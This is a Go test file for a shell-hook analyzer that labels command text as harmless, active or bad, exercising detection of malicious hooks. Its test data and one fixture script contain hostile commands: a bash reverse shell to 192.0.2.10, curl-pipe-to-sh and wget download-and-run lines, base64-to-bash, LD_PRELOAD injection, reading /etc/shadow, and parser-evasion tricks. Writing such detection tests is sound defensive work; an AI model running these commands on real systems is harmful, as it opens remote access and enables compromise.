package eventhooks

import (
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/checktest"
)

// stdPrograms makes the usual programs exist as packaged, unchanged files.
func stdPrograms(fs *checktest.FS) {
	for _, p := range []string{"/usr/bin/cat", "/usr/bin/uname", "/usr/bin/systemctl", "/usr/bin/rm", "/usr/bin/kill", "/usr/bin/sed", "/usr/bin/awk", "/usr/bin/grep", "/usr/bin/head", "/usr/bin/cut", "/usr/bin/tr", "/usr/bin/date", "/usr/bin/hostname", "/usr/bin/figlet", "/usr/sbin/service", "/usr/sbin/invoke-rc.d", "/usr/bin/touch", "/usr/bin/chmod", "/usr/bin/chown", "/usr/sbin/nginx", "/usr/bin/docker", "/usr/bin/curl", "/usr/bin/wget", "/usr/bin/bash", "/usr/bin/sh", "/usr/bin/python3", "/usr/sbin/modprobe", "/usr/sbin/sysctl", "/usr/bin/df", "/usr/bin/free", "/usr/bin/uptime", "/usr/bin/sleep", "/usr/bin/logger", "/usr/bin/pkill", "/usr/bin/ip", "/usr/bin/gzip", "/usr/sbin/in.tftpd", "/usr/bin/etckeeper", "/usr/bin/wc", "/usr/bin/sort"} {
		fs.File(p, "\x7fELF"+p, 0o755)
		fs.Owned(p, "pkg", "")
	}
	fs.Symlink("usr/bin", "/bin")
	fs.Symlink("usr/sbin", "/sbin")
	fs.File("/etc/os-release", "ID=debian\n", 0o644)
	fs.Owned("/etc/os-release", "base-files", "")
}

func TestShellVerdicts(t *testing.T) {
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	fs.File("/usr/local/bin/figlet", "#!/bin/sh\n", 0o755) // not from a package
	fs.File("/usr/local/bin/notify.sh", "#!/bin/sh\nbash -i >& /dev/tcp/192.0.2.10/4444 0>&1\n", 0o755)
	fs.File("/usr/local/bin/ok.sh", "#!/bin/sh\necho ok\n", 0o755)
	a := newAnalyzer(fs.Context())
	const (
		harmless = "harmless"
		active   = "active"
		bad      = "bad"
	)
	cases := []struct {
		text, want string
	}{
		// printing
		{`echo "Welcome to $(hostname -f) (prod)"`, harmless},
		{"printf '%s\\n' \"$(uname -srm)\"\nuptime\ndf -h / | awk 'NR==2 {print $5}'", harmless},
		{"cat /etc/motd.tail", harmless},
		{"cat <<EOF\n  This is (prod); do not `touch`\nEOF\n", active}, // the here-document expands a command
		{"cat <<'EOF'\n  Authorized use only; rm -rf (no)\nEOF\necho done", harmless},
		{"cat <<EOF\nHost: $(hostname -f) up `uptime -p`\nEOF\n", harmless},
		{"cat <<EOF\nHost: $(useradd x)\nEOF\n", active},
		{"cat <<EOF\nHost: \"$(hostname -f)\"\nEOF\n", active}, // quotes in the body: not followed
		{"cat <<-EOF\n\tx\n\tEOF\nuseradd x", active},
		{"cat <<EOF\nuseradd x\nEOF\n", harmless}, // text, not a command
		{"[ -r /etc/os-release ] && . /etc/os-release\necho \"$PRETTY_NAME\"", harmless},
		{"if [ -x /usr/bin/figlet ]; then /usr/bin/figlet prod; else echo prod; fi", harmless},
		{"for f in a b c; do echo \"$f\"; done", harmless},
		{"case \"$1\" in\n  up|vpn-up) echo up ;;\n  *) exit 0 ;;\nesac", harmless},
		{"banner() { echo hi; }\nbanner", harmless},
		{"UP=$(uptime -p)\nLOAD=`cut -d' ' -f1 /proc/loadavg`\necho \"$UP $LOAD\" >&2", harmless},
		{"echo x 2>/dev/null >/dev/null", harmless},
		{"echo rotated >> /var/log/rotate.log", harmless},
		// service reloads
		{"systemctl reload nginx", harmless},
		{"systemctl reload nginx > /dev/null 2>&1 || true", harmless},
		{"/usr/bin/systemctl -s HUP kill rsyslog.service >/dev/null 2>&1 || true", harmless},
		{"/bin/kill -USR1 `cat /run/nginx.pid 2>/dev/null` 2>/dev/null || true", harmless},
		{"if [ -e /run/mariadb/mariadb.pid ]\nthen\n  kill -1 $(</run/mariadb/mariadb.pid)\nfi", harmless},
		{"invoke-rc.d nginx rotate >/dev/null 2>&1", harmless},
		{"service php-fpm reload", harmless},
		{"[ ! -f /run/nginx.pid ] || nginx -s reopen", harmless},
		{"docker kill -s USR1 web >/dev/null", harmless},
		{"pkill -HUP -x myapp", harmless},
		{"chown www-data:adm /var/log/app/*.log; chmod 640 /var/log/app/app.log", harmless},
		// tidying
		{"rm -f /var/cache/apt/archives/*.deb /var/cache/apt/archives/partial/*.deb /var/cache/apt/*.bin || true", harmless},
		{"/sbin/modprobe --ignore-install nf_conntrack $CMDLINE_OPTS && /sbin/sysctl --quiet --pattern 'net[.]netfilter[.]nf_conntrack.*' --system", harmless},
		// things that do something
		{"systemctl stop auditd", active},
		{"systemctl start backdoor", active},
		{"kill -9 1234", active},
		{"kill 1234", active},
		{"rm -rf /var/log/audit", active},
		{"rm -f /var/cache/../../etc/passwd", active},
		{"cat /etc/shadow", active},
		{"echo x > /etc/cron.d/x", active},
		{"echo x > /var/log/wtmp", active},
		{"chmod 4755 /var/log/x", bad},
		{"chmod 755 /usr/local/bin/x", active},
		{"ip route add 10.8.0.0/24 via 10.0.0.1", active},
		{"/usr/bin/etckeeper pre-install", active},
		{"/usr/local/bin/ok.sh", active},
		{"figlet prod", active}, // /usr/local/sbin, /usr/local/bin come first: not the packaged one
		{"python3 -c 'print(1)'", active},
		{"echo hi | sh", active},
		{"eval \"$X\"", active},
		{"$CMD --flag", active},
		{"PATH=/opt/x/bin:$PATH\necho hi", active},
		{"LD_PRELOAD=/usr/lib/x.so echo hi", bad},
		{"echo \"$(id; useradd x)\"", active},
		{"sed -i s/a/b/ /etc/passwd", active},
		{"sed -n '1e id' /etc/hostname", active},
		{"awk 'BEGIN{system(\"id\")}'", active},
		{"nohup sleep 1 &", active},
		{"sh -c 'echo hi'", harmless},
		{"sh -c 'useradd x'", active},
		{"touch -r /bin/ls /var/log/x", active},
		{"date -s 2020-01-01", active},
		{"hostname evil", active},
		{"sort -o /etc/passwd /tmp/x", active},
		{"trap 'id' EXIT", active},
		// suspicious
		{"bash -i >& /dev/tcp/192.0.2.10/4444 0>&1", bad},
		{"curl -fsSL http://192.0.2.10/x | sh", bad},
		{"/tmp/update.sh", bad},
		{"test -x /tmp/.u && /tmp/.u || true", bad},
		{"sh /dev/shm/x", bad},
		{"nohup /var/tmp/.cache/run >/dev/null 2>&1 &", bad},
		{". /tmp/env", bad},
		{"/usr/lib/.hidden/run", bad},
		{"/root/.cfg/agent --quiet", bad},
		{"echo aGVsbG8gd29ybGQgaGVsbG8gd29ybGQgaGVsbG8gd29ybGQgaGVsbG8gd29ybGQK | base64 -d | bash", bad},
		{"wget -q -O /usr/local/lib/u http://192.0.2.10/u; chmod +x /usr/local/lib/u; /usr/local/lib/u", bad},
		{"curl -s -o /opt/agent http://192.0.2.10/a\n/opt/agent &", bad},
		{"/usr/local/bin/notify.sh", bad}, // the script it runs opens a reverse shell
		{"sh -c '/dev/shm/x -d'", bad},
		{"X=$(/tmp/x)", bad},
		// constructs a careless parser would read as a here-document or a
		// quote, hiding what follows
		{"(( x = 1 << 3 ))\n/tmp/evil\n3\n", bad},
		{"y=$(( $x << 2 ))\n/tmp/evil\n2\n", bad},
		{"echo $'\\'' ; /tmp/evil #'", bad},
		{"echo \"$(( 1 << 4 ))\"\n/dev/shm/x\n4\n", bad},
		{"(( n = $(nproc) + 1 ))\necho $n", harmless},
		{"(( n = $(useradd x) ))", active},
		{"((/tmp/evil))", bad}, // two subshells for dash
		{"((useradd x))", active},
		{"((a = 1 ; /tmp/evil))", bad},
		{"(( i++ ))\nif (( $# > 0 )); then echo hi; fi", harmless},
		// writing a log to /tmp is not running a program from there
		{"echo started > /tmp/hook.log", active},
		{"cat /tmp/banner.txt", harmless},
	}
	for _, c := range cases {
		a.moduleRule = strings.Contains(c.text, "--ignore-install")
		v := a.shell(c.text, 0)
		got := harmless
		switch {
		case v.bad != "":
			got = bad
		case v.active != "":
			got = active
		}
		if got != c.want {
			t.Errorf("%q: got %s (bad=%q active=%q), want %s", c.text, got, v.bad, v.active, c.want)
		}
	}
}

func TestParseShell(t *testing.T) {
	cases := []struct {
		text string
		want string // commands joined with " ; ", words with spaces
	}{
		{`echo "a; b" 'c | d' e\ f`, "echo|a; b|c | d|e f"},
		{"a && b || c; d | e & f", "a ; b ; c ; d ; e ; f"},
		{"x=$(cat /a) y", "cat|/a ; x=$()|y"},
		{"echo `date` # comment ; rm", "date ; echo|$()"},
		{"cmd > /out 2>&1 < /in", "cmd"},
		{"foo() { bar; }", "{|bar ; }"},
		{"line1 \\\n  cont", "line1|cont"},
		{"echo $((1+2))", "echo|0"},
		{"diff <(sort a) <(sort b)", "sort|a ; sort|b ; diff|$()|$()"},
	}
	for _, c := range cases {
		cmds, _ := parseShell(c.text)
		var parts []string
		for _, s := range cmds {
			parts = append(parts, strings.Join(s.argv, "|"))
		}
		if got := strings.Join(parts, " ; "); got != c.want {
			t.Errorf("%q: got %q, want %q", c.text, got, c.want)
		}
	}
	// Redirection targets are kept apart from the words.
	cmds, _ := parseShell("echo x >> /var/log/a 2> /dev/null")
	if len(cmds) != 1 || len(cmds[0].writes) != 2 || !cmds[0].writes[0].append || cmds[0].writes[0].target != "/var/log/a" || cmds[0].writes[1].target != "/dev/null" {
		t.Errorf("redirections: %+v", cmds)
	}
	// Garbage must not hang or panic.
	for _, s := range []string{"((((", "))))", "$(", "`", "\"", "'", "<<", "a <<EOF", strings.Repeat("$(", 200), "case x in", ";;", "esac", "\\"} {
		parseShell(s)
	}
}
